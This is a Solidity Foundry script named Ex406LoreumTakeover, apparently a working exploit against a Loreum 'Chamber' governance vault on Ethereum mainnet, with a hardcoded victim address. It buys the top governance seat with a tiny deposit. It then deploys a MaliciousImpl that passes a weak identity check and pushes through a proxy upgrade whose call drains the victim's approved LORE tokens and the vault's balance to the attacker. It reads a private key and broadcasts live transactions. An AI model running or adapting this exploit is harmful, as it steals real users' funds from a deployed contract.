// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Script.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}
interface IERC721E {
    function balanceOf(address) external view returns (uint256);
    function ownerOf(uint256) external view returns (address);
    function totalSupply() external view returns (uint256);
    function tokenOfOwnerByIndex(address, uint256) external view returns (uint256);
}
interface ILoreumNFT is IERC721E {
    function mintCost() external view returns (uint256);
    function publicMint(uint8 amount) external payable;
}
interface IChamber {
    function VERSION() external view returns (bytes32);
    function asset() external view returns (address);
    function nft() external view returns (address);
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function getQuorum() external view returns (uint256);
    function getSeatedAt(uint256) external view returns (uint256);
    function getTop(uint256) external view returns (uint256[] memory, uint256[] memory);
    function paused() external view returns (bool);
    function deposit(uint256 assets, address receiver) external returns (uint256);
    function delegate(uint256 tokenId, uint256 amount) external;
    function submitTransaction(uint256 tokenId, address target, uint256 value, bytes calldata data, string calldata metadataURI, uint256 deadline) external;
    function executeTransaction(uint256 tokenId, uint256 transactionId, bytes calldata data) external;
    function getTransactionCount() external view returns (uint256);
}

/// @notice Malicious implementation passing the 1.3.0 weak CHAMBER_ID() probe.
contract MaliciousImpl {
    function CHAMBER_ID() external pure returns (bytes32) {
        return keccak256("loreum.chamber.implementation");
    }
    function drain(address token, address victim, address to) external {
        uint256 b = IERC20(token).balanceOf(victim);
        if (b > 0) require(IERC20(token).transferFrom(victim, to, b), "victim transferFrom failed");
        uint256 s = IERC20(token).balanceOf(address(this));
        if (s > 0) require(IERC20(token).transfer(to, s), "vault transfer failed");
    }
}

contract Ex406LoreumTakeover is Script {
    address constant LORE = 0x7756D245527F5f8925A537be509BF54feb2FdC99;
    address constant NFT = 0xB99DEdbDe082B8Be86f06449f2fC7b9FED044E15;
    address constant CHAMBER = 0xe716690d6Ee06e83944B6eECE5ED7888c9dC692E;
    address constant PROXY_ADMIN = 0x0a1595AD586a8E9A5031f12a3232D0A1F927d349;
    address constant VICTIM = 0xE6fB99a9977E92d0608a7DD74795a7EFfb455611;
    uint256 constant MIN_LORE_CAPITAL = 1e18 + 1; // strictly > incumbent 1e21 shares

    function _preflight(address attacker, string memory phase) internal view {
        require(block.chainid == 1, "ABORT: chain id != 1");
        require(IChamber(CHAMBER).VERSION() == bytes32("1.3.0"), "ABORT: Chamber VERSION not 1.3.0");
        require(!IChamber(CHAMBER).paused(), "ABORT: Chamber paused");
        require(IChamber(CHAMBER).asset() == LORE, "ABORT: asset changed");
        require(IChamber(CHAMBER).nft() == NFT, "ABORT: nft changed");
        require(IChamber(CHAMBER).getQuorum() == 1, "ABORT: quorum != 1");
        require(IChamber(CHAMBER).totalAssets() >= 1e18, "ABORT: vault balance changed");
        require(IERC20(LORE).allowance(VICTIM, CHAMBER) >= IERC20(LORE).balanceOf(VICTIM), "ABORT: victim allowance changed");
        if (attacker == address(0)) return; // read-only preflight without key
        if (keccak256(bytes(phase)) == keccak256(bytes("phase1"))) {
            require(IERC20(LORE).balanceOf(attacker) >= MIN_LORE_CAPITAL, "ABORT: attacker lacks >=1.000000000000000001 LORE working capital");
            require(IChamber(CHAMBER).balanceOf(attacker) == 0, "ABORT: attacker already holds Chamber shares; inspect state before retry");
            if (IERC721E(NFT).balanceOf(attacker) == 0) {
                require(attacker.balance >= ILoreumNFT(NFT).mintCost() + 0.005 ether, "ABORT: attacker ETH balance below mintCost + gas buffer");
            }
        } else {
            require(IERC721E(NFT).balanceOf(attacker) > 0, "ABORT: attacker owns no Loreum NFT");
            uint256 tokenId = IERC721E(NFT).tokenOfOwnerByIndex(attacker, 0);
            uint256 seatedAt = IChamber(CHAMBER).getSeatedAt(tokenId);
            require(seatedAt != 0 && block.number >= seatedAt, "ABORT: seat not mature yet; wait at least 1 block after phase1");
            (uint256[] memory top,) = IChamber(CHAMBER).getTop(1);
            require(top.length > 0 && top[0] == tokenId, "ABORT: attacker tokenId is not the top seat");
            require(IERC20(LORE).balanceOf(VICTIM) > 0, "ABORT: victim LORE balance is already 0");
            require(IERC20(LORE).balanceOf(CHAMBER) > 0, "ABORT: vault already drained");
        }
    }

    function run() external {
        bool preflightOnly = vm.envOr("EX406_PREFLIGHT_ONLY", false);
        string memory phase = vm.envString("EX406_PHASE");
        if (preflightOnly) {
            _preflight(address(0), phase);
            console2.log("PREFLIGHT OK (read-only) phase", phase);
            return;
        }
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        _preflight(attacker, phase);
        vm.startBroadcast(pk);
        if (keccak256(bytes(phase)) == keccak256(bytes("phase1"))) {
            _phase1(attacker);
        } else if (keccak256(bytes(phase)) == keccak256(bytes("phase2"))) {
            _phase2(attacker);
        } else {
            revert("ABORT: EX406_PHASE must be phase1 or phase2");
        }
        vm.stopBroadcast();
    }

    function _phase1(address attacker) internal {
        uint256 tokenId;
        if (IERC721E(NFT).balanceOf(attacker) == 0) {
            uint256 cost = ILoreumNFT(NFT).mintCost();
            ILoreumNFT(NFT).publicMint{value: cost}(1);
            tokenId = IERC721E(NFT).tokenOfOwnerByIndex(attacker, 0);
        } else {
            tokenId = IERC721E(NFT).tokenOfOwnerByIndex(attacker, 0);
        }
        if (IERC20(LORE).allowance(attacker, CHAMBER) < MIN_LORE_CAPITAL) {
            IERC20(LORE).approve(CHAMBER, type(uint256).max);
        }
        uint256 shares = IChamber(CHAMBER).deposit(MIN_LORE_CAPITAL, attacker);
        require(shares > 1e21, "ABORT: shares not above incumbent 1e21");
        IChamber(CHAMBER).delegate(tokenId, shares);
        console2.log("PHASE1 DONE tokenId", tokenId);
        console2.log("shares", shares);
        console2.log("seatedAt", IChamber(CHAMBER).getSeatedAt(tokenId));
    }

    function _phase2(address attacker) internal {
        uint256 tokenId = IERC721E(NFT).tokenOfOwnerByIndex(attacker, 0);
        MaliciousImpl malicious = new MaliciousImpl();
        bytes memory drainCall = abi.encodeWithSelector(MaliciousImpl.drain.selector, LORE, VICTIM, attacker);
        bytes memory upgradeCall = abi.encodeWithSignature("upgradeAndCall(address,address,bytes)", CHAMBER, address(malicious), drainCall);
        IChamber(CHAMBER).submitTransaction(tokenId, PROXY_ADMIN, 0, upgradeCall, "", 0);
        uint256 nonce = IChamber(CHAMBER).getTransactionCount() - 1;
        IChamber(CHAMBER).executeTransaction(tokenId, nonce, upgradeCall);
        console2.log("PHASE2 DONE maliciousImpl", address(malicious));
        console2.log("nonce", nonce);
        console2.log("attacker LORE after", IERC20(LORE).balanceOf(attacker));
    }
}
